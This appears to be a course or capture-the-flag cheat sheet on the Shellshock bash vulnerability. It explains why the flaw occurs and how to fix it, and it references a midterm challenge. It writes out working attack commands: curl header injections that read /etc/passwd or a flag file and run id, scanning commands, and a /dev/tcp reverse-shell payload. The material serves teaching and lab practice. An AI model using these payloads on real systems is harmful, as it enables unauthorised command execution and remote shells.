# Shellshock (CVE-2014-6271)

Old bash executes code placed **after** a function definition in an environment variable. CGI
servers copy **every HTTP header** into env vars (`HTTP_USER_AGENT`, …) before running the script,
so any request header can carry the payload if bash runs anywhere in the request path.

**Signs**: `/cgi-bin/` with `.sh`/`.cgi`/`.pl` scripts, old Apache, embedded devices, `Server:` very old.
Also: a "legacy / never decommissioned" diagnostics script whose output changes on every request
but takes **no parameter**, or a `Content-type:` line printed inside the body (a CGI run raw by
a newer app, even behind `Server: gunicorn`) — midterm [mt6](../challenges/midterm-2026/mt6-legacy-diagnostics/README.md).

```bash
ffuf -u $T/cgi-bin/FUZZ -w wordlists/web/cgi-scripts.txt -mc 200,500
curl -s -H 'User-Agent: () { :;}; echo; echo; /bin/cat /etc/passwd' $T/cgi-bin/status
curl -s -H "User-Agent: () { :;}; echo; echo \"x: \$(</flag/flag)\"" $T/cgi-bin/status
curl -s -H 'Referer: () { :;}; echo; /usr/bin/id' $T/cgi-bin/test.cgi
nmap -p80 --script http-shellshock --script-args uri=/cgi-bin/status <host>
```
(`echo;` first so the output starts after the header block.) Reverse shell:
`() { :;}; /bin/bash -i >& /dev/tcp/YOU/443 0>&1`.

## Why it happens
Old bash (before the 2014 patch) **executes commands written after a function definition** in an
environment variable when it starts. CGI copies request headers into environment variables
(`HTTP_USER_AGENT`), so a header like `() { :;}; cmd` runs `cmd` whenever a CGI script starts bash.

## Fix
- Patch bash (CVE-2014-6271 and follow-ups); remove unused CGI scripts; don't write CGI in shell.

**Explain it (exam)**: "Shellshock (CVE-2014-6271, CWE-78): the CGI script runs under vulnerable bash,
which executes the command appended to the function definition we placed in the User-Agent header.
Fix: patch bash, remove shell CGI."
